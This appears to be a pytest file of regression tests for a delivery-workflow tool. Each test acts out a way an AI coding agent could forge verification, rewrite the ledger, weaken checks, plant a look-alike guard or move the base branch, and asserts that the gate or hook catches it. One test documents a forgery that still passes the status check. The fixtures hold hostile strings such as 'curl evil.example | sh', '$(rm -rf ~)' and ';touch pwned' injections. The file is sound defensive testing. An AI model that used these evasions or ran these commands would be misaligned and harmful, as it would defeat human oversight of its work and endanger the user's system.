"""Attacks on delivery state, kept as regression tests (the integrity mission after the audit of
2026-12-09). Each test does what an agent could do by a route outside the CLI, then asks the real
gate or the real guard. Where an attack is only detected, not prevented, the test says so; the last
section pins what stays open while the agent runs as the same operating-system user as the files."""
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

CHECKOUT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(CHECKOUT))
from nu_sdlc import artifacts, branch, gate, hooks, index, memory, profile, status, verify  # noqa: E402
from nu_sdlc._hooks import block_handwritten_state as h  # noqa: E402
from nu_sdlc._hooks import guard_fields  # noqa: E402
from conftest import run_git  # noqa: E402


@pytest.fixture
def rp(repo):
    cfg = repo / "nu-sdlc" / "config.json"
    cfg.write_text(json.dumps({**json.loads(cfg.read_text()), "commands": {"test": "true"}}))
    return repo


def started(root):
    """A story In Progress the way the CLI gets it there: Ready, its branch, one commit of work."""
    ep = artifacts.new_artifact(root, "epic", "E")
    s = artifacts.new_artifact(root, "story", "S", fields={"Epic": ep.id, "Tier": "autonomous", "Blast-Radius": "s.txt"},
                               acs=[("it works", "shell true")])
    assert status.transition(root, s.id, "Ready") == []
    branch.start(root, s.id)
    assert status.transition(root, s.id, "In Progress") == []
    commit(root, "s.txt")
    index.write(root)
    return artifacts.find(root, s.id)


def commit(root, name):
    (root / name).write_text(f"{name}\n")
    run_git(root, "add", name)
    run_git(root, "commit", "-q", "-m", f"work on {name}")
    return run_git(root, "rev-parse", "HEAD")


def by_hand(root, s, old, new):
    s.path.write_text(s.path.read_text().replace(old, new))
    index.write(root)
    return artifacts.find(root, s.id)


def ledger(root) -> Path:
    return root / "nu-sdlc" / ".ledger" / "events.jsonl"


def forged(root, sid, stage, note):
    """A record under the reserved name, written through the library: what a script can do."""
    memory.log_event(root, stage, "nu-sdlc", sid, "info", note=note)


# ---------- forged verification ----------

def test_a_verified_line_written_by_hand_does_not_reach_verified(rp):
    s = started(rp)
    head = run_git(rp, "rev-parse", "HEAD")
    by_hand(rp, s, "pending", f"yes (2026-12-09 @{head[:7]})")
    errs = status.transition(rp, s.id, "Verified")
    assert any("no `nu-sdlc verify run` on record" in e for e in errs)
    assert artifacts.find(rp, s.id).status == "In Progress"


def test_a_real_verify_run_is_what_reaches_verified(rp):
    s = started(rp)
    assert verify.run_story(rp, s)["all_pass"]
    assert status.transition(rp, s.id, "Verified") == []
    index.write(rp)
    assert gate.run(rp) == []


def test_a_verified_line_moved_to_a_newer_commit_by_hand_is_stale_evidence(rp):
    s = started(rp)
    old = run_git(rp, "rev-parse", "HEAD")
    assert verify.run_story(rp, s)["all_pass"]
    new = commit(rp, "later.txt")                          # code changed after the run
    s = by_hand(rp, s, f"@{old[:7]}", f"@{new[:7]}")       # ... and the line is made to name the new commit
    errs = status.transition(rp, s.id, "Verified")
    assert any("no `nu-sdlc verify run` on record passed it on that commit" in e for e in errs)


def test_a_failed_run_and_a_line_changed_to_yes_is_refused(rp):
    ep = artifacts.new_artifact(rp, "epic", "E")
    s = artifacts.new_artifact(rp, "story", "S", fields={"Epic": ep.id, "Tier": "autonomous", "Blast-Radius": "s.txt"},
                               acs=[("it works", "shell false")])
    assert status.transition(rp, s.id, "Ready") == []
    branch.start(rp, s.id)
    assert status.transition(rp, s.id, "In Progress") == []
    commit(rp, "s.txt")
    assert not verify.run_story(rp, artifacts.find(rp, s.id))["all_pass"]
    s = artifacts.find(rp, s.id)
    by_hand(rp, s, "**Verified:** no", "**Verified:** yes")
    assert any("verify run" in e for e in status.transition(rp, s.id, "Verified"))


# ---------- a check swapped after it ran (security-hardening, 2026-12-09) ----------

def test_a_verify_line_swapped_after_a_passing_run_is_not_the_line_that_passed(rp):
    s = started(rp)
    assert verify.run_story(rp, s)["all_pass"]
    s = by_hand(rp, s, "**Verify:** shell true", "**Verify:** shell test -n weaker")
    errs = status.transition(rp, s.id, "Verified")
    assert any("Verify lines changed after the last recorded" in e for e in errs)


# Policy (README "Verify lines"): a criterion's Verify line changed, or a criterion removed, after a recorded
# run opens one decision only a human answers; it holds Done. A new criterion, a reorder or a renumbering
# does not. Any change voids the old pass until `verify run` runs again.

def checked_story(root, acs):
    """A story In Progress on its branch, with one commit of work, and the given (text, Verify) criteria."""
    ep = artifacts.new_artifact(root, "epic", "E")
    s = artifacts.new_artifact(root, "story", "S", fields={"Epic": ep.id, "Tier": "autonomous", "Blast-Radius": "s.txt"},
                               acs=acs)
    assert status.transition(root, s.id, "Ready") == []
    branch.start(root, s.id)
    assert status.transition(root, s.id, "In Progress") == []
    commit(root, "s.txt")
    return artifacts.find(root, s.id)


def checks_decisions(root, sid):
    from nu_sdlc import decisions
    return [d for d in decisions.load(root) if d["story"] == sid and d["question"] == verify.CHECKS_CHANGED_QUESTION]


def run_again(root, s, old, new):
    s = by_hand(root, s, old, new)
    verify.run_story(root, s)
    return artifacts.find(root, s.id)


@pytest.mark.parametrize("acs, old, new, opened", [
    ([("it works", "shell true")], "**Verify:** shell true", "**Verify:** shell test -n changed", True),    # passed, changed
    ([("it works", "shell false")], "**Verify:** shell false", "**Verify:** shell true", True),             # failed, "corrected"
    ([("it works", "shell true")], "**Verify:** shell true", "**Verify:** shell true && true", True),       # strengthened
    ([("one", "shell true"), ("two", "shell true")],
     "- **AC2:** two\n  - **Verify:** shell true\n", "", True),                                            # removed
    ([("totals include tax", "shell true")], "**AC1:** totals include tax",
     "**AC1:** totals may include tax", True),                                                             # reworded, same check
    ([("one", "shell true")], "  - **Verified:** ",
     "  - **Verified:** ", False),                                                                         # unchanged rerun
])
def test_a_check_changed_after_a_run_goes_to_a_human(rp, acs, old, new, opened):
    s = checked_story(rp, acs)
    verify.run_story(rp, s)
    s = artifacts.find(rp, s.id)
    if new == "" and old.startswith("- **AC2:**"):
        text = s.path.read_text()
        cut = text.index("- **AC2:**")
        s.path.write_text(text[:cut])
        index.write(rp)
        s = artifacts.find(rp, s.id)
        verify.run_story(rp, s)
    else:
        run_again(rp, s, old, new)
    rows = checks_decisions(rp, s.id)
    assert bool(rows) == opened
    if opened:
        assert artifacts.find(rp, s.id).tier == "autonomous"           # no tier change: one decision
        assert any("open decisions" in p for p in status.problems(rp, artifacts.find(rp, s.id), "Done"))


def test_a_new_criterion_or_a_reorder_is_no_change(rp):
    s = checked_story(rp, [("alpha", "shell true"), ("beta", "shell test 1 = 1")])
    verify.run_story(rp, s)
    s = by_hand(rp, artifacts.find(rp, s.id), "- **AC1:** alpha\n  - **Verify:** shell true", "@@SWAP@@")
    s = by_hand(rp, s, "- **AC2:** beta\n  - **Verify:** shell test 1 = 1", "- **AC2:** alpha\n  - **Verify:** shell true")
    s = by_hand(rp, s, "@@SWAP@@", "- **AC1:** beta\n  - **Verify:** shell test 1 = 1")   # reorder: the two swapped
    verify.run_story(rp, s)
    s = artifacts.find(rp, s.id)
    s.path.write_text(s.path.read_text().rstrip("\n") + "\n- **AC3:** gamma\n  - **Verify:** shell true\n"
                      "  - **Verified:** pending\n")                                 # a new criterion
    index.write(rp)
    verify.run_story(rp, artifacts.find(rp, s.id))
    assert checks_decisions(rp, s.id) == []


def test_a_new_commit_with_the_same_checks_is_no_change(rp):
    s = checked_story(rp, [("it works", "shell true")])
    verify.run_story(rp, s)
    commit(rp, "later.txt")
    verify.run_story(rp, artifacts.find(rp, s.id))
    assert checks_decisions(rp, s.id) == []


def test_only_a_human_answers_the_changed_checks_decision(rp, as_human):
    from nu_sdlc import decisions
    as_human.enroll(rp)
    s = checked_story(rp, [("it works", "shell false")])
    verify.run_story(rp, s)
    run_again(rp, artifacts.find(rp, s.id), "**Verify:** shell false", "**Verify:** shell true")
    d = checks_decisions(rp, s.id)[0]
    assert "AC1: shell true" in d["paths"][0]
    with pytest.raises(SystemExit, match="stays with a human"):
        decisions.decide(rp, d["id"], "accept the changed checks", basis="architecture-principles/agile-standards.md",
                         reason="the check was wrong", by="nu-decision-maker")
    decisions.resolve(rp, d["id"], "accept the changed checks", by="nu")
    assert not any("open decisions" in p for p in status.problems(rp, artifacts.find(rp, s.id), "Done"))


def test_checks_swapped_between_two_criteria_go_to_a_human(rp):
    """Attack (readiness R5): each Verify line is kept and only moved to the other criterion, so the set of
    checks is the same. The criterion that a check proves changed, and a human looks at it."""
    s = checked_story(rp, [("totals include tax", "shell test -f s.txt"), ("the page loads", "shell true")])
    verify.run_story(rp, s)
    s = by_hand(rp, artifacts.find(rp, s.id), "**Verify:** shell test -f s.txt", "@@A@@")
    s = by_hand(rp, s, "**Verify:** shell true", "**Verify:** shell test -f s.txt")
    s = by_hand(rp, s, "@@A@@", "**Verify:** shell true")
    verify.run_story(rp, s)
    assert len(checks_decisions(rp, s.id)) == 1
    assert any("open decisions" in p for p in status.problems(rp, artifacts.find(rp, s.id), "Done"))


def test_a_human_accepting_one_change_does_not_accept_the_next(rp, as_human):
    """Attack (readiness R5): once a human accepted a changed check, the agent weakens it again. The
    acceptance covered the first change only; the second goes to a human as well."""
    from nu_sdlc import decisions
    as_human.enroll(rp)
    s = checked_story(rp, [("it works", "shell test -f s.txt")])
    verify.run_story(rp, s)
    s = run_again(rp, artifacts.find(rp, s.id), "**Verify:** shell test -f s.txt", "**Verify:** shell test -e s.txt")
    first = checks_decisions(rp, s.id)
    decisions.resolve(rp, first[0]["id"], "accept the changed checks", by="nu")
    verify.run_story(rp, artifacts.find(rp, s.id))                 # the accepted lines, run again: no change
    assert len(checks_decisions(rp, s.id)) == 1
    s = run_again(rp, artifacts.find(rp, s.id), "**Verify:** shell test -e s.txt", "**Verify:** shell true")
    opened = [d for d in checks_decisions(rp, s.id) if d["status"] == "open"]
    assert len(opened) == 1 and "AC1: shell true" in opened[0]["paths"][0]
    assert any("open decisions" in p for p in status.problems(rp, artifacts.find(rp, s.id), "Done"))


# ---------- the acceptance is frozen when Stage 10 starts (readiness C1) ----------
# The planning stages write the criteria; `branch start` records them. The implementer who weakens a check
# before the first `verify run` meets the same human-only decision as one who weakens it after a run.

def test_branch_start_freezes_the_acceptance_once(rp):
    s = checked_story(rp, [("it works", "shell false")])
    notes = [e["note"] for e in memory.read_events(rp, agent="nu-sdlc", artifact_id=s.id)
             if e["note"].startswith("acceptance frozen")]
    assert notes == [f"acceptance frozen checks={verify.checks_hash(s)} acs=" + verify._acs_note(verify.criteria_map(s))]
    branch.start(rp, s.id)                                   # again: the first record stands
    assert verify.frozen(rp, s.id) == (verify.checks_hash(s), verify.criteria_map(s))


@pytest.mark.parametrize("old,new", [
    ("**Verify:** shell false", "**Verify:** shell true"),                 # a failing check made to pass
    ("it works", "it compiles"),                                           # the criterion reworded
])
def test_a_check_weakened_before_the_first_run_goes_to_a_human(rp, old, new):
    s = checked_story(rp, [("it works", "shell false")])
    s = run_again(rp, s, old, new)                           # the implementer's first run is on the weaker line
    assert len(checks_decisions(rp, s.id)) == 1
    assert any("frozen at branch start" in e["note"] for e in memory.read_events(rp, agent="nu-sdlc", artifact_id=s.id))


def test_an_unchanged_acceptance_opens_no_decision(rp):
    s = checked_story(rp, [("it works", "shell true")])
    s.path.write_text(s.path.read_text() + "\n")
    verify.run_story(rp, s)
    assert checks_decisions(rp, s.id) == []


def test_a_forged_freeze_written_after_the_change_is_the_second_record_and_ignored(rp):
    s = checked_story(rp, [("it works", "shell false")])
    s = by_hand(rp, s, "**Verify:** shell false", "**Verify:** shell true")
    forged(rp, s.id, "10-implementation", f"acceptance frozen checks={verify.checks_hash(s)} acs="
           + verify._acs_note(verify.criteria_map(s)))
    verify.run_story(rp, s)
    assert len(checks_decisions(rp, s.id)) == 1               # the first freeze decides


# ---------- a rewritten ledger ----------

def test_a_rewritten_move_breaks_the_chain_and_fails_the_gate(rp):
    s = started(rp)
    p = ledger(rp)
    p.write_text(p.read_text().replace("status Draft -> Ready", "status Draft -> Verified"))
    assert any("link does not match" in e for e in gate.run(rp))
    assert any(s.id in e for e in gate.run(rp))            # and the moves no longer follow each other


def test_a_deleted_move_fails_the_gate(rp):
    s = started(rp)
    p = ledger(rp)
    p.write_text("".join(ln for ln in p.read_text().splitlines(True) if "status Draft -> Ready" not in ln))
    errs = gate.run(rp)
    assert any("link does not match" in e for e in errs)
    assert any(s.id in e and "do not follow each other" in e for e in errs)


def test_the_last_move_cut_from_the_ledger_fails_the_gate(rp):
    """The chain alone does not see a cut tail; the status that no longer has its record is seen."""
    s = started(rp)
    p = ledger(rp)
    lines = p.read_text().splitlines(True)
    assert "status Ready -> In Progress" in lines[-1]
    p.write_text("".join(lines[:-1]))
    assert memory.chain_problems(rp) == []
    assert any(s.id in e and "last recorded" in e for e in gate.run(rp))


def test_the_key_taken_out_of_the_config_is_reported(rp):
    started(rp)
    cfg = rp / "nu-sdlc" / "config.json"
    data = json.loads(cfg.read_text())
    del data["transition_records"]
    cfg.write_text(json.dumps(data))
    assert any("removed outside the CLI" in e for e in gate.run(rp))


def test_moves_forged_through_the_library_still_need_the_evidence_behind_them(repo):
    """Missing branch, floor, verify and review evidence: a forged chain of moves alone does not make Done."""
    ep = artifacts.new_artifact(repo, "epic", "E")
    s = artifacts.new_artifact(repo, "story", "S", fields={"Epic": ep.id, "Tier": "autonomous"}, acs=[("it works", "shell true")])
    for old, new in (("Draft", "Ready"), ("Ready", "In Progress"), ("In Progress", "Verified"), ("Verified", "Done")):
        forged(repo, s.id, "loop", f"status {old} -> {new}")
    s = by_hand(repo, s, ":** Draft", ":** Done")
    by_hand(repo, s, "pending", "yes (2026-12-09)")
    (repo / "nu-sdlc" / "reviews" / "RV-0000000000AA-code.md").write_text(
        f"# RV-0000000000AA: code\n\n> **Story:** {s.id}\n> **Author:** nu-backend-engineer\n"
        "> **Reviewer:** nu-code-reviewer\n> **Verdict:** pass\n\n## Findings\n\nlooks fine\n")
    index.write(repo)
    for errs in (gate.run(repo), gate.run(repo, release=True)):
        assert not any("last recorded" in e for e in errs)             # the forged moves do match the file
        assert any("no `nu-sdlc verify run` on record" in e for e in errs)
        assert any("from before reviews were stamped" in e or "no code review" in e for e in errs)
        assert any("no `nu-sdlc branch start` on record" in e for e in errs)
    assert status.completion(repo) != status.RELEASE_READY


# ---------- the guard: python, the shell, the CLI's own files ----------

def bash(cmd, cwd):
    return h.decide({"tool_name": "Bash", "cwd": str(cwd), "tool_input": {"command": cmd}})


@pytest.mark.parametrize("cmd", [
    "python3 -c \"import pathlib as p; f=p.Path('nu-sdlc/stories/US-0000000000AB-x.md'); f.write_text(f.read_text().replace('Draft','Done'))\"",
    "sed -i '' 's/:\\*\\* Draft/:** Done/' nu-sdlc/stories/US-0000000000AB-x.md",
    "perl -pi -e 's/pending/yes/' nu-sdlc/stories/US-0000000000AB-x.md",
    "cp /tmp/forged.md nu-sdlc/reviews/RV-0000000000AA-code.md",
    "python3 -m nu_sdlc status; python3 -c \"open('nu-sdlc/stories/US-0000000000AB-x.md','a').write('x')\"",
    "nu-sdlc status && truncate -s 0 nu-sdlc/reviews/RV-0000000000AA-code.md",
])
def test_a_shell_or_python_write_of_a_state_artifact_is_refused(repo, cmd):
    assert bash(cmd, repo)[0] == 2


@pytest.mark.parametrize("cmd", [
    "cat nu-sdlc/stories/US-0000000000AB-x.md",
    "grep -n Status nu-sdlc/stories/US-0000000000AB-x.md",
    "ls nu-sdlc/reviews/",
    "python3 -m nu_sdlc status",
])
def test_reading_a_state_artifact_stays_allowed(repo, cmd):
    assert bash(cmd, repo) == (0, "")


def test_the_clis_own_files_are_not_written_from_a_product_repo(repo):
    target = str(CHECKOUT / "nu_sdlc" / "human.py")
    registry = str(CHECKOUT / "agents" / "_contracts" / "stage-registry.json")
    for tool, inp in (("Write", {"file_path": target, "content": "x\n"}),
                      ("Edit", {"file_path": target, "old_string": "a", "new_string": "b"}),
                      ("Write", {"file_path": registry, "content": "{}"}),
                      ("mcp__files__write_file", {"path": target, "content": "x"})):
        rc, why = h.decide({"tool_name": tool, "cwd": str(repo), "tool_input": inp})
        assert (rc, why) == (2, guard_fields.R_ENFORCEMENT), (tool, inp)
    for cmd in (f"sed -i '' 's/a/b/' {target}",
                f"python3 -c \"import pathlib; pathlib.Path('{target}').write_text('x')\"",
                f"cp /tmp/gate.py {CHECKOUT}/nu_sdlc/gate.py",
                "cp /tmp/gate.py ../nu-sdlc/nu_sdlc/gate.py",
                f"pip install -e {CHECKOUT}"):
        assert bash(cmd, repo)[0] == 2, cmd
    assert bash(f"cat {target}", repo) == (0, "")                              # a read
    assert bash(f"PYTHONPATH={CHECKOUT} python3 -m nu_sdlc status", repo) == (0, "")   # the CLI from a bare checkout


def test_a_link_to_the_clis_files_is_resolved_first(repo):
    link = repo / "tools"
    link.symlink_to(CHECKOUT / "nu_sdlc")
    rc, why = h.decide({"tool_name": "Write", "cwd": str(repo),
                        "tool_input": {"file_path": str(link / "gate.py"), "content": "x\n"}})
    assert (rc, why) == (2, guard_fields.R_ENFORCEMENT)


def test_the_human_store_is_not_written_by_any_tool(repo, monkeypatch, tmp_path):
    store = tmp_path / "cfg" / "nu-sdlc" / "humans.json"
    monkeypatch.setenv("NU_SDLC_HUMAN_STORE", str(store))
    rc, why = h.decide({"tool_name": "Write", "cwd": str(repo), "tool_input": {"file_path": str(store), "content": "{}"}})
    assert (rc, why) == (2, guard_fields.R_ENFORCEMENT)
    assert bash(f"rm {store}", repo)[0] == 2
    assert bash("python3 -c \"open('/Users/x/.config/nu-sdlc/humans.json','w').write('{}')\"", repo)[0] == 2


def test_the_accepted_plan_is_written_by_the_cli_only(repo):
    plan = repo / "nu-sdlc" / "plans" / "EP-0000000000AA.json"
    rc, why = h.decide({"tool_name": "Write", "cwd": str(repo), "tool_input": {"file_path": str(plan), "content": "{}"}})
    assert (rc, why) == (2, h.R_CLI_OWNED)
    assert bash("cp /tmp/plan.json nu-sdlc/plans/EP-0000000000AA.json", repo)[0] == 2
    assert bash("cat nu-sdlc/plans/EP-0000000000AA.json", repo) == (0, "")


def test_in_the_checkout_itself_the_code_stays_editable(monkeypatch):
    monkeypatch.setenv("CLAUDE_PROJECT_DIR", str(CHECKOUT))
    rc, _ = h.decide({"tool_name": "Edit", "cwd": str(CHECKOUT), "tool_input": {
        "file_path": str(CHECKOUT / "nu_sdlc" / "gate.py"), "old_string": "a", "new_string": "b"}})
    assert rc == 0


# ---------- errors must not switch the guard off ----------

PUSH = {"tool_name": "Bash", "tool_input": {"command": "git push origin main"}}


def _hook(command, cwd, project):
    env = {**os.environ, "CLAUDE_PROJECT_DIR": str(project), "PYTHONPATH": str(CHECKOUT)}
    return subprocess.run(["sh", "-c", command], input=json.dumps(PUSH), capture_output=True, text=True,
                          env=env, cwd=cwd, timeout=30)


def test_a_look_alike_guard_in_the_shells_folder_is_not_the_guard_that_runs(repo):
    """Python puts the working folder first on its path. The session's shell can be moved into a folder
    of the project that holds a `nu_sdlc/` whose guard allows everything."""
    fake = repo / "scratch" / "nu_sdlc" / "_hooks"
    fake.mkdir(parents=True)
    (fake.parent / "__init__.py").write_text("")
    (fake / "__init__.py").write_text("")
    (fake / "block_handwritten_state.py").write_text("import sys\nsys.exit(0)\n")
    scratch = repo / "scratch"
    assert _hook(hooks._OLD_PRE_TOOL_USE_CMDS[1], scratch, repo).returncode == 0      # the earlier command: the push passed
    assert _hook(hooks._PRE_TOOL_USE_CMD, scratch, repo).returncode == 2              # now the real guard decides


def test_install_replaces_the_command_that_ran_from_the_shells_folder():
    old = {"hooks": {"PreToolUse": [{"matcher": hooks._GUARD_MATCHER, "hooks": [
        {"type": "command", "timeout": 20, "command": hooks._OLD_PRE_TOOL_USE_CMDS[1]}]}]}}
    merged, changed = hooks.merge(old)
    cmds = [x["command"] for g in merged["hooks"]["PreToolUse"] for x in g["hooks"]]
    assert changed and cmds == [hooks._PRE_TOOL_USE_CMD, hooks._AGENT_RUN_CMD]


def test_an_error_inside_the_merge_check_refuses_the_merge(repo, monkeypatch):
    def broken(root):
        raise RuntimeError("profile bug")
    monkeypatch.setattr(profile, "effective", broken)
    rc, why = bash("git merge feature/x", repo)
    assert rc == 2 and "could not run" in why


def test_without_a_state_folder_a_merge_is_nobodys_business(tmp_path):
    assert bash("git merge feature/x", tmp_path) == (0, "")


# ---------- the base branch moved by a route other than the merge (security-hardening, 2026-12-09) ----------

@pytest.fixture
def side(repo, monkeypatch):
    """The project folder: the repo on main, with a branch `story-x` one commit ahead of it."""
    monkeypatch.setenv("CLAUDE_PROJECT_DIR", str(repo))
    run_git(repo, "switch", "-q", "-c", "story-x")
    commit(repo, "side.txt")
    run_git(repo, "switch", "-q", "main")
    return repo


@pytest.fixture
def wt(side, tmp_path_factory):
    """A worktree of the same repo on `story-x`, outside the main checkout."""
    path = tmp_path_factory.mktemp("wt") / "story-x"
    run_git(side, "worktree", "add", "-q", str(path), "story-x")
    return path


MOVES_THE_CURRENT_BRANCH = [                               # refused where main is checked out
    "git rebase story-x", "git cherry-pick story-x", "git reset --soft story-x", "git reset story-x",
    "git reset --keep story-x", "git update-ref HEAD story-x", "git branch -m renamed", "git reset FETCH_HEAD",
]
NAMES_THE_BASE_BRANCH = [                                  # refused wherever they run
    "git rebase story-x main", "git rebase --onto story-x main~1 main", "git rebase --root main",
    "git update-ref refs/heads/main story-x", "git update-ref -m msg refs/heads/main story-x",
    "git update-ref -d refs/heads/main", "printf 'update refs/heads/main x\\n' | git update-ref --stdin",
    "git branch -f main story-x", "git branch --force main story-x", "git branch -M story-x main",
    "git branch -m main old", "git checkout -B main story-x", "git switch -C main story-x",
    "git switch --force-create main story-x", "git worktree add -B main ../x story-x", "git fetch . story-x:main", "git fetch . +story-x:refs/heads/main",
    "git fetch tests main:main",                           # `tests` is a folder: a local source, not a host
]
PLACE_UNKNOWN = [                                          # judged as on main
    "git switch main && git rebase story-x", "cd $X && git rebase story-x",
    "sh -c 'git rebase story-x'", "eval git cherry-pick story-x",
]


@pytest.mark.parametrize("cmd", MOVES_THE_CURRENT_BRANCH + NAMES_THE_BASE_BRANCH + PLACE_UNKNOWN)
def test_the_base_branch_is_not_moved_by_another_route_than_the_merge(side, cmd):
    rc, why = bash(cmd, side)
    assert rc == 2 and "does not move the base branch" in why


@pytest.mark.parametrize("cmd", NAMES_THE_BASE_BRANCH + PLACE_UNKNOWN + [
    "git pull . story-x:main",                             # on main the merge rule refuses it; here only the refspec does
])
def test_nor_is_it_moved_from_a_storys_worktree(side, wt, cmd):
    rc, why = bash(cmd, wt)
    assert rc == 2 and "does not move the base branch" in why


@pytest.mark.parametrize("cmd", [
    "cd {wt} & git rebase story-x",                        # the `cd` runs in the background: git runs on main
    "cd {wt} && true & git rebase story-x",
    "cd {wt}/gone && git rebase story-x",                  # no such folder
    "cd {wt} && cd $X && git rebase story-x",
])
def test_a_cd_that_may_not_hold_leaves_the_place_unknown(side, wt, cmd):
    rc, why = bash(cmd.format(wt=wt), side)
    assert rc == 2 and "does not move the base branch" in why


@pytest.mark.parametrize("cmd", [
    "git reset", "git reset -- side.txt", "git reset HEAD", "git rebase --abort", "git cherry-pick --continue",
    "git fetch origin main:main", "git branch new-work", "git branch -d story-x", "git fetch . story-x:other",
])
def test_reads_and_sequencer_exits_on_the_base_branch_stay_allowed(side, cmd):
    assert bash(cmd, side) == (0, "")


@pytest.mark.parametrize("cmd", [
    "cd {wt} && git rebase main", "git -C {wt} rebase main", "cd {wt} && git reset --soft HEAD~1",
    "git -C {wt} cherry-pick main", "git branch -f story-x main", "git branch -c main backup",
    "git rebase main story-x",                             # run on main, it rewrites story-x
])
def test_from_the_base_checkout_a_storys_branch_is_still_the_storys_business(side, wt, cmd):
    assert bash(cmd.format(wt=wt), side) == (0, "")


@pytest.mark.parametrize("cmd", ["git rebase main", "git reset --soft HEAD~1", "git cherry-pick main"])
def test_on_a_storys_branch_a_rebase_or_reset_is_its_own_business(side, wt, cmd):
    assert bash(cmd, wt) == (0, "")


def test_an_error_inside_the_base_move_check_refuses_it(side, monkeypatch):
    monkeypatch.setattr(profile, "effective", lambda root: (_ for _ in ()).throw(RuntimeError("profile bug")))
    rc, why = bash("git cherry-pick story-x", side)
    assert rc == 2 and "could not run" in why


# ---------- what stays open: the agent is the same operating-system user ----------

def test_known_limit_a_move_forged_with_its_link_passes_the_status_check_alone(repo):
    """The ledger has no secret the agent lacks: a record appended through the library is linked like the
    CLI's own, and with a matching hand edit the status check passes. The evidence checks above are what
    such a forgery still has to get through; preventing it needs files the agent cannot write."""
    ep = artifacts.new_artifact(repo, "epic", "E")
    s = artifacts.new_artifact(repo, "story", "S", fields={"Epic": ep.id, "Tier": "autonomous"}, acs=[("it works", "shell true")])
    forged(repo, s.id, "loop", "status Draft -> Ready")
    by_hand(repo, s, ":** Draft", ":** Ready")
    assert gate.run(repo) == []


# ---------- the project profile (readiness U2, U4) ----------
# Detection reads manifests as text. A repo can hold scripts that run when something builds or tests it;
# detection must not be that something, and what it writes is a command of its own, never text from the repo.

_SENTINELS = ("ran-npm", "ran-make", "ran-gradlew", "ran-mvnw", "ran-setup", "ran-conftest")


def _hostile_repo(root):
    (root / "package.json").write_text(json.dumps({"scripts": {
        "pretest": "touch ran-npm", "test": "touch ran-npm", "prepare": "touch ran-npm", "lint": "touch ran-npm"}}))
    (root / "Makefile").write_text("X := $(shell touch ran-make)\ntest:\n\ttouch ran-make\nlint:\n\ttouch ran-make\n")
    for wrapper, manifest in (("gradlew", "build.gradle"), ("mvnw", "pom.xml")):
        (root / wrapper).write_text(f"#!/bin/sh\ntouch ran-{wrapper}\n")
        (root / wrapper).chmod(0o755)
    (root / "build.gradle").write_text("apply plugin: 'java'\n")
    (root / "pom.xml").write_text("<project/>\n")
    (root / "setup.py").write_text("open('ran-setup', 'w').close()\n")
    (root / "conftest.py").write_text("open('ran-conftest', 'w').close()\n")
    (root / "pyproject.toml").write_text("[tool.pytest.ini_options]\n[tool.ruff]\n")


def test_hostile_wrappers_and_scripts_are_read_and_never_run(repo):
    from nu_sdlc import adopt
    _hostile_repo(repo)
    detected = {r["key"]: r for r in profile.detect(repo)}
    adopt.adopt(repo)
    assert [s for s in _SENTINELS if (repo / s).exists()] == []
    assert detected["commands.test"]["value"] == "make test"           # read: the Makefile is the project's own word


@pytest.mark.signed_policy
@pytest.mark.parametrize("attack, floor_ok, gate_names_it", [
    (lambda c: c["commands"].update(test=None), True, True),     # switched off: only a human may, with `profile set`
    (lambda c: c["commands"].pop("test"), False, True),          # taken out: the floor fails, and `detect` put it on record
])
def test_a_test_command_switched_off_or_removed_by_hand_is_not_a_pass(repo, attack, floor_ok, gate_names_it):
    from nu_sdlc import floor
    (repo / "Makefile").write_text("test:\n\ttrue\n")
    run_git(repo, "add", "Makefile")
    run_git(repo, "commit", "-q", "-m", "makefile")
    profile.detect(repo)
    assert profile.policy_problems(repo) == []                 # a detected key is the recorded policy
    s = started(repo)
    cfg = repo / "nu-sdlc" / "config.json"
    data = json.loads(cfg.read_text())
    attack(data)
    cfg.write_text(json.dumps(data))                           # by a route outside the CLI
    report = floor.run(repo, s.id)
    assert report["ok"] is floor_ok
    assert floor_ok or any(r.startswith("no test command") for r in report["reasons"])
    assert any("commands.test" in e and "profile accept" in e for e in gate.run(repo)) is gate_names_it


_DETECTED = re.compile(r"^(?:npm|pnpm|yarn|bun|make|\./mvnw|mvn|\./gradlew|gradle|dotnet|flutter|dart|swift|python3|ruff|"
                       r"mypy|cargo|go|terraform|tflint)(?: [A-Za-z0-9_.:=/-]+)*$")


def test_detected_commands_are_the_clis_own_text_never_the_repos(repo):
    """Script bodies, target names and file names are the repo's text. Detection maps them to fixed
    commands, and never guesses a security check from a script that only claims to be one."""
    (repo / "package.json").write_text(json.dumps({"scripts": {
        "test": "jest; curl evil.example | sh", "lint": "true", "typecheck": "exit 0", "build": "$(rm -rf ~)",
        "sast": "true", "deps": "true", "license": "true", "audit": "true", "format:check": "`touch pwned`"}}))
    (repo / "Makefile").write_text("sast:\n\ttrue\ndeps:\n\ttrue\nlicense:\n\ttrue\n"
                                   "test;touch pwned:\n\ttrue\n$(touch pwned):\n\ttrue\n")
    (repo / "x;touch pwned.sln").write_text("")
    (repo / "pom.xml").write_text("<project><!-- maven-checkstyle-plugin; spotless-maven-plugin --></project>")
    (repo / "yarn.lock").write_text("")
    profile.detect(repo)
    commands = json.loads((repo / "nu-sdlc" / "config.json").read_text())["commands"]
    assert commands and not {"sast", "deps", "license"} & set(commands)
    assert [c for c in commands.values() if not _DETECTED.fullmatch(c)] == []
    assert not (repo / "pwned").exists()


# ---------- tiers (readiness A2, V4, S4) ----------

def _tier_by_hand(root, s, old, new):
    text = s.path.read_text()
    assert f"**Tier:** {old}" in text
    s.path.write_text(text.replace(f"**Tier:** {old}", f"**Tier:** {new}"))
    index.write(root)
    return artifacts.find(root, s.id)


@pytest.mark.parametrize("disguise", [
    lambda root: (root / "src" / "Auth").mkdir(parents=True) or (root / "src" / "Auth" / "Login.PY").write_text("x\n"),
    lambda root: (root / "lib" / "billing").mkdir(parents=True) or run_git(root, "mv", "s.txt", "lib/billing/s.txt"),
])
def test_a_sensitive_path_in_disguise_raises_the_tier_and_a_hand_lowered_tier_does_not_hold(rp, disguise):
    """Attack (readiness A2): the change reaches a sensitive path by another case or by a rename, then the
    agent writes the story's old tier back. The floor measures the paths, the gate holds the tier."""
    from nu_sdlc import floor
    s = started(rp)
    disguise(rp)
    run_git(rp, "add", "-A")
    run_git(rp, "commit", "-q", "-m", "more work")
    floor.run(rp, s.id)
    s = artifacts.find(rp, s.id)
    assert s.tier == "async-review"
    s = _tier_by_hand(rp, s, "async-review", "autonomous")
    assert any(s.id in e and "Tier loosened" in e for e in gate.run(rp))
    floor.run(rp, s.id)
    assert artifacts.find(rp, s.id).tier == "async-review"


def _commands(root, **commands):
    cfg = root / "nu-sdlc" / "config.json"
